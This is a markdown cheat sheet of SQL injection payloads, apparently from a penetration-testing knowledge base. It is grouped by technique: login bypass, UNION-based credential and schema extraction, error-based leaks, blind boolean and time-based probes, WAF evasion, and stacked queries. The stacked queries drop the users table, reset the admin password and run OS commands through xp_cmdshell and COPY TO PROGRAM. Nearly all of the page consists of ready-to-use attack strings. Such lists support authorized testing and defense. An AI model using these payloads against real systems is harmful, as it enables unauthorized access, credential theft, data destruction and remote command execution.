---
title: SQLi
description: >-
  SQL injection payloads for authentication bypass, UNION queries, error-based,
  blind, time-based, stacked-query, and WAF-bypass testing.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SQLi

## SQL Injection Payloads & Filter Bypass — Cheat Sheet

{% hint style="info" %}
**What is SQL injection?**

SQL injection (SQLi) happens when application input alters a database query. Payload choice depends on query syntax, database engine, number of columns, and whether results, errors, or response delays are visible.
{% endhint %}

Adapt the quote and parentheses to the surrounding query. MySQL line comments need whitespace after `--`, shown here as `-- -`. UNION examples need the correct column count and compatible types; stacked statements depend on driver support. Database functions and privileges differ by engine and version.

<details open>

<summary>Query Context & Dialect Checks</summary>

This Oracle fragment checks string-expression evaluation; it does not deliberately raise an error or bypass authentication.

{% code title="String concatenation test — Oracle" overflow="wrap" %}
```sql
' || (SELECT '' FROM dual) || '
```
{% endcode %}

</details>

<details open>

<summary>Authentication Bypass</summary>

{% code title="Classic OR bypass" overflow="wrap" %}
```sql
' OR '1'='1
```
{% endcode %}

{% code title="OR bypass with comment" overflow="wrap" %}
```sql
' OR '1'='1'-- -
```
{% endcode %}

{% code title="OR bypass with block comment" overflow="wrap" %}
```sql
' OR '1'='1'/*
```
{% endcode %}

{% code title="Comment out password check" overflow="wrap" %}
```sql
admin'-- -
```
{% endcode %}

{% code title="Numeric OR bypass" overflow="wrap" %}
```sql
' OR 1=1-- -
```
{% endcode %}

{% code title="MySQL hash comment bypass" overflow="wrap" %}
```sql
' OR 1=1#
```
{% endcode %}

{% code title="Parenthesized OR bypass" overflow="wrap" %}
```sql
') OR ('1'='1
```
{% endcode %}

{% code title="Parenthesized bypass with comment" overflow="wrap" %}
```sql
') OR ('1'='1'-- -
```
{% endcode %}

{% code title="UNION login bypass" overflow="wrap" %}
```sql
' UNION SELECT 1,'admin','password'-- -
```
{% endcode %}

{% code title="Empty-string comparison" overflow="wrap" %}
```sql
' OR ''='
```
{% endcode %}

</details>

<details open>

<summary>UNION-Based</summary>

{% code title="Detect one column" overflow="wrap" %}
```sql
' UNION SELECT NULL-- -
```
{% endcode %}

{% code title="Detect two columns" overflow="wrap" %}
```sql
' UNION SELECT NULL,NULL-- -
```
{% endcode %}

{% code title="Detect three columns" overflow="wrap" %}
```sql
' UNION SELECT NULL,NULL,NULL-- -
```
{% endcode %}

{% code title="Column count via ORDER BY" overflow="wrap" %}
```sql
' ORDER BY 1-- -
```
{% endcode %}

{% code title="Extract credentials" overflow="wrap" %}
```sql
' UNION SELECT username,password FROM users-- -
```
{% endcode %}

{% code title="List tables — MySQL/PostgreSQL" overflow="wrap" %}
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
```
{% endcode %}

{% code title="List columns — MySQL/PostgreSQL" overflow="wrap" %}
```sql
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -
```
{% endcode %}

{% code title="Get MySQL version" overflow="wrap" %}
```sql
' UNION SELECT @@version,NULL-- -
```
{% endcode %}

{% code title="Get PostgreSQL version" overflow="wrap" %}
```sql
' UNION SELECT version(),NULL-- -
```
{% endcode %}

{% code title="Get MSSQL server name" overflow="wrap" %}
```sql
' UNION SELECT @@servername,NULL-- -
```
{% endcode %}

</details>

<details open>

<summary>Error-Based</summary>

{% code title="Conditional scalar-subquery error — MySQL" overflow="wrap" %}
```sql
' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)-- -
```
{% endcode %}

The conditional scalar-subquery probe uses MySQL numeric truth evaluation. A true condition returns `1`; the alternate branch attempts to return multiple rows and can raise an error. It is not a PostgreSQL boolean expression.

{% code title="ExtractValue error leak — MySQL" overflow="wrap" %}
```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- -
```
{% endcode %}

{% code title="UpdateXML error leak — MySQL" overflow="wrap" %}
```sql
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)-- -
```
{% endcode %}

{% code title="Floor error leak — MySQL" overflow="wrap" %}
```sql
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
```
{% endcode %}

{% code title="CONVERT error leak — MSSQL" overflow="wrap" %}
```sql
' AND 1=CONVERT(int,(SELECT @@version))-- -
```
{% endcode %}

{% code title="CAST error leak — PostgreSQL" overflow="wrap" %}
```sql
' AND 1=CAST((SELECT version()) AS int)-- -
```
{% endcode %}

</details>

<details open>

<summary>Blind Boolean-Based</summary>

{% code title="True condition test" overflow="wrap" %}
```sql
' AND 1=1-- -
```
{% endcode %}

{% code title="False condition test" overflow="wrap" %}
```sql
' AND 1=2-- -
```
{% endcode %}

{% code title="Version fingerprint — MySQL" overflow="wrap" %}
```sql
' AND SUBSTRING(@@version,1,1)='5'-- -
```
{% endcode %}

{% code title="Table existence check" overflow="wrap" %}
```sql
' AND (SELECT COUNT(*) FROM users)>0-- -
```
{% endcode %}

{% code title="Binary search on character" overflow="wrap" %}
```sql
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64-- -
```
{% endcode %}

{% code title="Database-name length — MySQL" overflow="wrap" %}
```sql
' AND LENGTH((SELECT database()))>5-- -
```
{% endcode %}

</details>

<details open>

<summary>Blind Time-Based</summary>

{% code title="Five-second delay — MySQL" overflow="wrap" %}
```sql
' AND SLEEP(5)-- -
```
{% endcode %}

{% code title="Five-second delay — MSSQL" overflow="wrap" %}
```sql
'; WAITFOR DELAY '0:0:5'-- -
```
{% endcode %}

{% code title="Five-second delay — PostgreSQL" overflow="wrap" %}
```sql
' AND (SELECT 1 FROM pg_sleep(5))=1-- -
```
{% endcode %}

{% code title="Conditional delay — MySQL" overflow="wrap" %}
```sql
' AND IF(1=1,SLEEP(5),0)-- -
```
{% endcode %}

{% code title="Conditional delay — MSSQL" overflow="wrap" %}
```sql
'; IF (1=1) WAITFOR DELAY '0:0:5'-- -
```
{% endcode %}

{% code title="Conditional delay — PostgreSQL" overflow="wrap" %}
```sql
' AND (SELECT 1 FROM pg_sleep(CASE WHEN (1=1) THEN 5 ELSE 0 END))=1-- -
```
{% endcode %}

{% code title="CPU benchmark delay — MySQL" overflow="wrap" %}
```sql
' OR BENCHMARK(10000000,SHA1('test'))-- -
```
{% endcode %}

</details>

<details open>

<summary>Stacked Queries</summary>

{% code title="Drop table" overflow="wrap" %}
```sql
'; DROP TABLE users-- -
```
{% endcode %}

{% code title="Insert new record" overflow="wrap" %}
```sql
'; INSERT INTO users VALUES('hacker','hacked')-- -
```
{% endcode %}

{% code title="Modify admin password" overflow="wrap" %}
```sql
'; UPDATE users SET password='hacked' WHERE username='admin'-- -
```
{% endcode %}

{% code title="OS command execution — MSSQL" overflow="wrap" %}
```sql
'; EXEC xp_cmdshell('whoami')-- -
```
{% endcode %}

{% code title="OS command execution — PostgreSQL" overflow="wrap" %}
```sql
'; COPY (SELECT '') TO PROGRAM 'id'-- -
```
{% endcode %}

</details>

<details open>

<summary>WAF Bypass</summary>

{% code title="MySQL inline comment bypass" overflow="wrap" %}
```sql
' /*!UNION*/ /*!SELECT*/ 1,2,3-- -
```
{% endcode %}

{% code title="URL-encoded keywords" overflow="wrap" %}
```sql
' %55NION %53ELECT 1,2,3-- -
```
{% endcode %}

{% code title="Alternating-case bypass" overflow="wrap" %}
```sql
' uNiOn SeLeCt 1,2,3-- -
```
{% endcode %}

{% code title="Newline bypass" overflow="wrap" %}
```sql
' UNION%0ASELECT%0A1,2,3-- -
```
{% endcode %}

{% code title="Version-specific comment bypass — MySQL" overflow="wrap" %}
```sql
' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3-- -
```
{% endcode %}

{% code title="Comment as whitespace" overflow="wrap" %}
```sql
'/**/UNION/**/SELECT/**/1,2,3-- -
```
{% endcode %}

{% code title="Subquery instead of OR — Oracle" overflow="wrap" %}
```sql
' AND 1=(SELECT 1 FROM dual WHERE 1=1)-- -
```
{% endcode %}

</details>
